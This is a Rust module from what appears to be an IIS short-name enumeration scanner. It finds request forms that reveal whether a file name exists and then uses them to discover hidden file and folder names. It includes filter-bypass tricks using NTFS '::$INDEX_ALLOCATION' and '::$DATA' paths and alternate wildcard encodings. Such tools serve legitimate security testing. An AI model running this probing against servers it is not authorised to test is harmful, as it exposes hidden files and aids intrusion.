//! Finds request forms that tell "this name exists" from "nothing here", then asks them questions.
use crate::http::{encode, Answer, Ask, Client, Stop};
use serde::Serialize;

/// Harmless request types. POST can be added by the user, PUT, PATCH and DELETE are never used.
pub const METHODS: [&str; 5] = ["OPTIONS", "DEBUG", "TRACE", "GET", "HEAD"];
const TAILS: [&str; 11] = ["/~1.rem", "/~1/.rem", "/a.aspx", "/", "", "/.aspx", "/a.asmx", "/a.ashx", "/a.asp", "/a.shtml", "/a.html"];
/// `*` and `?`, and what Windows accepts instead when a filter blocks them.
const WILD: [(&str, &str); 2] = [("*", "%3F"), ("%3C", "%3E")];
const CANARY_EVERY: u64 = 100;
const MAX_ODD: u32 = 8;

/// Small random generator with a saved seed, so that a resumed scan asks the same questions.
pub struct Rng(pub u64);
impl Rng {
    fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }
    pub fn letters(&mut self, n: usize) -> String {
        (0..n).map(|_| b"bcdfghjkmpqvwxz"[(self.next() % 15) as usize] as char).collect()
    }
}

#[derive(Clone, Copy, PartialEq, Debug, Serialize)]
enum Compare {
    Status,
    Body,
}

#[derive(Clone, PartialEq, Debug, Serialize)]
struct Sig {
    status: u16,
    body: u64,
}

impl Sig {
    fn of(a: &Answer, c: Compare) -> Sig {
        Sig { status: a.status, body: if c == Compare::Body { a.sig } else { 0 } }
    }
}

/// One way of asking that works on this server.
#[derive(Clone, Debug, Serialize)]
pub struct Oracle {
    pub method: String,
    pub tail: String,
    /// Folder part of the path, with `/` or `::$INDEX_ALLOCATION/` at the end.
    pub folder: String,
    /// A made-up name that gave the "nothing here" answer.
    pub control: String,
    pub star: &'static str,
    pub one: &'static str,
    compare: Compare,
    hit: Sig,
    miss: Sig,
    #[serde(skip)]
    canary_at: u64,
    #[serde(skip)]
    odd: u32,
    #[serde(skip)]
    pub odd_total: u32,
    /// A pattern that must still be a hit later on.
    #[serde(skip)]
    known: String,
    #[serde(skip)]
    known_folder: String,
}

/// Methods x tails x wildcards, the promising ones first.
fn plans(methods: &[String], thorough: bool) -> Vec<(String, &'static str, (&'static str, &'static str))> {
    let mut out = vec![];
    for (w, wild) in WILD.into_iter().enumerate() {
        for (m, method) in methods.iter().enumerate() {
            let tails = match (thorough, w, m) {
                (true, _, _) | (_, 0, 0) => TAILS.len(),
                (_, 0, _) => 4,
                (_, _, 0) => 3,
                _ => 0,
            };
            out.extend(TAILS[..tails].iter().map(|t| (method.clone(), *t, wild)));
            // The error page text often differs for GET with an .aspx ending.
            if !thorough && w == 0 && method == "GET" {
                out.push((method.clone(), "/.aspx", wild));
            }
        }
    }
    out
}

impl Oracle {
    pub fn hit_status(&self) -> u16 {
        self.hit.status
    }
    pub fn miss_status(&self) -> u16 {
        self.miss.status
    }

    /// For short names. `folder` ends with `/`. None = no difference seen, so not vulnerable or nothing to find.
    pub fn find(http: &Client, rng: &mut Rng, folder: &str, methods: &[String], thorough: bool) -> Result<Option<Oracle>, Stop> {
        for (i, (m, t, wild)) in plans(methods, thorough).into_iter().enumerate() {
            let mut folders = vec![folder.to_string()];
            // This form of the folder name also passes some rules that protect a folder.
            if folder.len() > 1 && !folder.contains("::$") && (thorough || i < 3) {
                folders.push(format!("{}::$INDEX_ALLOCATION/", folder.trim_end_matches('/')));
            }
            for f in folders {
                let (a, b) = (format!("{}*~1*", rng.letters(6)), format!("{}*~1*", rng.letters(6)));
                if let Some(o) = Oracle::try_form(http, &m, t, wild, (&f, "*~1*"), (&f, [a, b]))? {
                    return Ok(Some(o));
                }
            }
        }
        Ok(None)
    }

    /// For full names, without wildcards. `known` are folders and names in them that probably exist.
    /// `here` is the folder that will be asked later.
    pub fn find_exact(http: &Client, rng: &mut Rng, here: &str, method: &str, known: &[(String, String)]) -> Result<Option<Oracle>, Stop> {
        let mut methods = vec![method];
        methods.extend(["OPTIONS", "TRACE"].into_iter().filter(|m| *m != method));
        for m in methods {
            // The stream makes folders answer like files, and it hides the ending from filters.
            for t in ["::$DATA/~1.rem", "::$DATA/~1/.rem"] {
                let controls = [rng.letters(9), format!("{}.aspx", rng.letters(9))];
                for (folder, name) in known {
                    if let Some(o) = Oracle::try_form(http, m, t, WILD[0], (folder, name), (here, controls.clone()))? {
                        return Ok(Some(o));
                    }
                }
            }
        }
        Ok(None)
    }

    /// `there` is a folder and a name that exists, `made_up` the folder to ask later and two names that do not.
    fn try_form(
        http: &Client,
        m: &str,
        t: &str,
        wild: (&'static str, &'static str),
        (at, there): (&str, &str),
        (f, made_up): (&str, [String; 2]),
    ) -> Result<Option<Oracle>, Stop> {
        let mut o = Oracle {
            method: m.into(),
            tail: t.into(),
            folder: f.into(),
            control: made_up[0].clone(),
            star: wild.0,
            one: wild.1,
            compare: Compare::Status,
            hit: Sig { status: 0, body: 0 },
            miss: Sig { status: 0, body: 0 },
            canary_at: 0,
            odd: 0,
            odd_total: 0,
            known: there.into(),
            known_folder: at.into(),
        };
        let ask = |folder: &str, pattern: &str, replay: bool| {
            http.get(&Ask {
                method: m,
                path: o.path_in(folder, pattern),
                vary: pattern,
                why: "check: does this request form give names away",
                replay,
            })
        };
        let h = ask(at, there, true)?;
        let n = ask(f, &made_up[0], true)?;
        let compare = if h.status != n.status {
            Compare::Status
        } else if m == "GET" && h.sig != n.sig {
            Compare::Body
        } else {
            return Ok(None);
        };
        // The same answers must come back, also for another made-up name.
        let n2 = ask(f, &made_up[1], true)?;
        let h2 = ask(at, there, false)?;
        let (hit, miss) = (Sig::of(&h, compare), Sig::of(&n, compare));
        if Sig::of(&h2, compare) != hit || Sig::of(&n2, compare) != miss {
            return Ok(None);
        }
        o.compare = compare;
        o.hit = hit;
        o.miss = miss;
        o.canary_at = http.sent() + CANARY_EVERY;
        Ok(Some(o))
    }

    /// `*` and `?` in the pattern are wildcards.
    pub fn path(&self, pattern: &str) -> String {
        self.path_in(&self.folder, pattern)
    }

    fn path_in(&self, folder: &str, pattern: &str) -> String {
        let p: String = pattern
            .chars()
            .map(|c| match c {
                '*' => self.star.to_string(),
                '?' => self.one.to_string(),
                c => encode(c.encode_utf8(&mut [0; 4])),
            })
            .collect();
        format!("{folder}{p}{}", self.tail)
    }

    pub fn ask(&mut self, http: &Client, pattern: &str, why: &str) -> Result<bool, Stop> {
        Ok(self.ask_many(http, &[pattern.to_string()], why)?[0])
    }

    /// Does anything match? One answer for every pattern, in the same order.
    pub fn ask_many(&mut self, http: &Client, patterns: &[String], why: &str) -> Result<Vec<bool>, Stop> {
        let mut out = Vec::with_capacity(patterns.len());
        for part in patterns.chunks(CANARY_EVERY as usize) {
            let asks: Vec<Ask> =
                part.iter().map(|p| Ask { method: &self.method, path: self.path(p), vary: p, why, replay: true }).collect();
            let answers = http.many(&asks)?;
            for (p, a) in part.iter().zip(answers) {
                out.push(self.judge(http, p, &a, why)?);
            }
            if http.sent() >= self.canary_at {
                self.canary(http)?;
                self.canary_at = http.sent() + CANARY_EVERY;
            }
        }
        Ok(out)
    }

    fn judge(&mut self, http: &Client, pattern: &str, a: &Answer, why: &str) -> Result<bool, Stop> {
        let s = Sig::of(a, self.compare);
        if s == self.hit || s == self.miss {
            self.odd = 0;
            return Ok(s == self.hit);
        }
        let again = http.get(&Ask { method: &self.method, path: self.path(pattern), vary: pattern, why, replay: false })?;
        let s = Sig::of(&again, self.compare);
        if s == self.hit || s == self.miss {
            return Ok(s == self.hit);
        }
        self.odd_total += 1;
        // Special characters are often blocked by filters. Only normal ones count as a warning sign.
        if pattern.chars().all(|c| c.is_ascii_alphanumeric() || "*?~._-".contains(c)) {
            self.odd += 1;
            if self.odd >= MAX_ODD {
                return Err(Stop::Changed("neither the known nor the unknown answer came back".into()));
            }
        }
        Ok(false)
    }

    /// Checks now and then that both known answers are still the same.
    fn canary(&mut self, http: &Client) -> Result<(), Stop> {
        // Its own generator: a resumed scan must keep asking the same questions elsewhere.
        let mut own = Rng(0x9E37_79B9 ^ http.sent().max(1));
        let made_up = self.control.replacen(|c: char| c.is_ascii_lowercase(), &own.letters(1), 1);
        for (folder, pattern, want) in [(&self.known_folder, &self.known, &self.hit), (&self.folder, &made_up, &self.miss)] {
            let why = "check: does the server still answer the same";
            let a = http.get(&Ask { method: &self.method, path: self.path_in(folder, pattern), vary: pattern, why, replay: false })?;
            if Sig::of(&a, self.compare) != *want {
                return Err(Stop::Changed(format!("{pattern} gave {}", a.status)));
            }
        }
        Ok(())
    }
}

/// `a.b.txt` = `a.b` and `.txt`
pub fn split(name: &str) -> (&str, &str) {
    name.rfind('.').filter(|&i| i > 0).map_or((name, ""), |i| (&name[..i], &name[i..]))
}
